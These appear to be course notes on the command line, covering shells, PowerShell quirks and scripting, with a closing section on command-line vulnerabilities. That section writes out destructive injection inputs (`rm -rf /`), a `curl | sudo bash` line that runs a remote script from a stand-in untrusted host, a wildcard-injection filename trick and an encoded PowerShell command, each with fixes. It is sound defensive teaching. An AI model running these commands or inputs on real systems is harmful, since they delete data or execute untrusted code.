# CLI

## History
History
* **1950s – batch**: cards in, printed output hours later. Nothing to type at.
* **1960s–80s** – terminal: time-sharing; Unix (1969) added the shell and pipe.
* **1980s–90s** – GUI: the WIMP / desktop metaphor - windows, icons, menus, pointer - then Windows 95 hid the prompt.
* **2000s–now** – the CLI returns: the Internet runs on headless servers. Headless Servers (image from Wikimedia/V.Grigas) The GUI won the desktop. Servers rarely have a GUI.

## Why Use the Command Line?
It composes. Small tools joined by pipes do work no
single program was written for.
It is complete. A GUI shows the options in its menus;
the CLI shows all of them, scripting ones included.
It is repeatable. A script runs the same way twice; clicks
have to be remembered.
It is where the work is. Servers are headless, reached
over SSH, and all that is left when a GUI will not start.
It is also stable: the same commands on Linux, macOS and WSL,
little changed since the 1970s.

## Different Shells (CLIs)
The Unix family: one shell language, several shells
Bash: POSIX sh plus extras (arrays, [[ ]]); the
default on most Linux
Zsh: the same language with more to configure; the
default on macOS
The Windows family: same idea, different pipe
PowerShell: the administration shell; its pipe
carries .NET objects, not text
CMD: legacy and unmaintained, not deprecated
WSL: Bash / Zsh run in a Linux system inside
Windows
Not shells: cloud CLIs (aws, az) and language REPLs
(python, node)

## Useful commands
<img width="541" height="371" alt="image" src="https://github.com/user-attachments/assets/fc7560f2-d200-4245-883e-477115aa92ff" />
<img width="541" height="371" alt="image" src="https://github.com/user-attachments/assets/5ba5af7c-9086-4d6c-8941-13497934faa7" />
<img width="537" height="370" alt="image" src="https://github.com/user-attachments/assets/2aa4561d-85ee-4670-8ea1-a141cb52b4be" />
<img width="533" height="353" alt="image" src="https://github.com/user-attachments/assets/156a926e-e83e-4951-b7b2-aee470fd40ad" />
<img width="530" height="366" alt="image" src="https://github.com/user-attachments/assets/aa62774f-8988-4b58-95e5-51bfcdf3bedd" />
<img width="536" height="368" alt="image" src="https://github.com/user-attachments/assets/a4d3d906-62e7-4deb-a28a-9ec58e211c9b" />
<img width="539" height="365" alt="image" src="https://github.com/user-attachments/assets/a6c36292-f806-4888-80c6-44f9dcd1e5cd" />
<img width="525" height="362" alt="image" src="https://github.com/user-attachments/assets/978daadb-d09f-4960-bcb7-eebf7e6f0872" />
<img width="533" height="365" alt="image" src="https://github.com/user-attachments/assets/eb22bb2c-e478-434c-980e-affe47e92675" />
<img width="542" height="370" alt="image" src="https://github.com/user-attachments/assets/641c23b2-61af-42da-9275-edb5cd18a091" />
<img width="533" height="365" alt="image" src="https://github.com/user-attachments/assets/09e78d25-9199-42a0-8223-7f57f8a415bc" />
<img width="540" height="367" alt="image" src="https://github.com/user-attachments/assets/e5dfa312-c4fc-46e7-b3e9-f7825c8b8848" />
<img width="539" height="368" alt="image" src="https://github.com/user-attachments/assets/01043fd4-073c-46a2-ad1c-3ea08483eca8" />
<img width="542" height="368" alt="image" src="https://github.com/user-attachments/assets/586f6e61-0863-4f1b-9fbe-86fab0012cd1" />
<img width="538" height="367" alt="image" src="https://github.com/user-attachments/assets/9eee2598-c7e6-46fc-a050-ae05c03b64dd" />
<img width="544" height="371" alt="image" src="https://github.com/user-attachments/assets/0504928e-6d2d-42b4-b069-de49e6efa445" />
<img width="543" height="368" alt="image" src="https://github.com/user-attachments/assets/683ec9e8-a6f1-4a69-b16a-fc8d40a6f705" />
<img width="540" height="370" alt="image" src="https://github.com/user-attachments/assets/020beaee-3b88-44fc-b599-0b22c13128a4" />

## PowerShell
### PowerShell: The Aliases Lie
**The Trap**:
* Alises carry the Unix **names** - ls, cp, mv, rm, cat - not the **flags**.
The real names are Verb-Noun - Get-ChildItem;
Get-Alias ls names the cmdlet behind a nickname.
ls -la runs and then fails. The alias resolves and
Get-ChildItem has neither -l nor -a.
Hidden files are -Force: ls -Force

### Text vs. Object Streams
<img width="531" height="328" alt="image" src="https://github.com/user-attachments/assets/2143c79f-7b90-49e3-8298-3e297ceea243" />

### Tool Equivalents
<img width="517" height="226" alt="image" src="https://github.com/user-attachments/assets/5ed25b46-50ac-43ab-8a62-d03e98bb180c" />

### Where PowerShell is Not Bash
No sudo. ”Run as Administrator” opens a new
elevated session not just one command.
A script does not run by default. A .ps1 file is
blocked by the execution policy until it is changed,
and it is run by path, .\file.ps1
Function parameters are named. param($Name) in
the function, Greet -Name "John" at the call. There is
no $1.
Loops take objects, not words: ForEach-Object
receives one object at a time down the pipe.

## Editors and Script Files
### CLI Text Editors: Nano, Vim
<img width="520" height="325" alt="image" src="https://github.com/user-attachments/assets/645770a6-31c4-4201-9efc-7e026e6ca1ad" />

### Script Files: Storing and Executing
<img width="515" height="319" alt="image" src="https://github.com/user-attachments/assets/51669a8f-0a89-4101-9e48-2dc6df955952" />

### Script Files: The Shebang
In Unix and Bash, the first line of a script tells the
operating system which interpreter to use:
#!/bin/bash.
Change it, e.g. to #!/usr/bin/python, and the file
behaves like a Python script.

### Scripts: Exit Status and Substitution
echo $? prints the status of the last command: 0 for
success, anything else for failure.
if grep -q pattern file; then echo "pattern found"; fi
make && ./run.sh runs the second only when the first
succeeds.
make || echo failed runs the second only when the
first fails.
now=$(date) runs the command first and substitutes
its output, so the variable holds the command
output as text.

## Vulnerabilities in the Command Line

### Injection and Unsafe Execution
Unquoted Variable Expansion in Bash:
Unquoted expansions undergo word splitting and
pathname expansion; their contents are not
reparsed as shell syntax.
Vulnerable Code: rm $filename

Unquoted Variable Expansion in Bash:
Unquoted expansions undergo word splitting and
pathname expansion; their contents are not
reparsed as shell syntax.
Vulnerable Code: rm $filename
Malicious Input: filename='file.txt; rm -rf /'
Result: Spaces split the expansion into multiple
arguments. rm interprets -rf as options and / as an
operand.
Fix: rm -- "$filename" - quoting keeps the value as
one argument; -- prevents a leading - from being
treated as an option.

### Injection: The "Curl | Bash" Anti-Pattern
curl "http://untrusted.com/install.sh" | sudo bash
The Risk: You are executing code from the internet
blindly.
The Fix: Download it first, read the code, and then
(maybe) execute it.

### Operational Security: History File Leaks
History File Leaks
Shells save command history to disk (e.g.,
.bash_history).
Danger: Typing secrets in flags.
mysql -pSecret123
Result: Password is stored in plain text on the
hard drive.
Fix: Use interactive prompts or environment
variables.

### Operational Security: Path Hijacking
Path Hijacking
The $PATH variable controls where the shell looks
for programs.
Danger: Adding . (current directory) to the start
of PATH (or in the path at all).
Scenario: Attacker puts a virus named ls in a
shared folder. You type ls, and the virus runs
instead of the real command

Rule of Thumb: Never trust input, and never trust the
current directory.

### Permission Laziness (1)
The ”chmod 777” trap
Action: Granting Read/Write/Execute
permissions to Everyone to fix a ”permission
denied” error.
Risk: Any user (or hacked web service) can
overwrite your scripts.
Scenario: Attacker modifies a startup script.
When you reboot, their malware runs with your
admin privileges.

### Permission Laziness (2)
Running as Root
Principle of Least Privilege: Always log in as a
standard user; use sudo only when necessary.
The Typo Hazard: rm -rf / home/foo/bar
(The space after the slash deletes the entire root
directory)

### Tricks and Obfuscation
Unix: Wildcard Injection — Concept: Filenames can
look like flags.
1 Attacker creates a file named -rf.
2 Admin runs rm * inside that folder.
3 Shell expands * to: file1 subdir -rf.
4 Command becomes: rm file1 subdir -rf.
5 Result: rm forces a recursive delete instead of
deleting the file named ”-rf”.
PowerShell Obfuscation — Attackers hide malicious
code using Base64 to bypass text scanners.
powershell.exe -EncodedCommand ZWNobyAiaGFja2VkIg==

### Further Studies
How can you prevent wildcard injection attacks,
such as the one with rm * shown in the slides?
The ”Curl | Bash” Problem: Find a recent example
of a supply-chain attack where a remote script was
compromised. If you must install software this way,
what specific steps should you take to verify the
script’s integrity before running it?
Principle of Least Privilege: Why is sudo safer
than logging in as root directly? Research the
concept of the ”Audit Trail” in system logs. How
does sudo help track who did what?

### Experiments
Path Hijacking: Create a safe experiment on your
own machine (or in a VM): Create a script named ’ls’
in a local folder, modify your $PATH, and see if you
can trick your shell into running it. How do modern
OSs (Windows/Linux) try to prevent this by default?
The Un-deletable File: Create a file named ’-i’.
What happens if you try to delete it with rm -i. Why?
How do you fix it?

### Lab 3
Find your way through a randomly generated file
tree using command line tools and scripts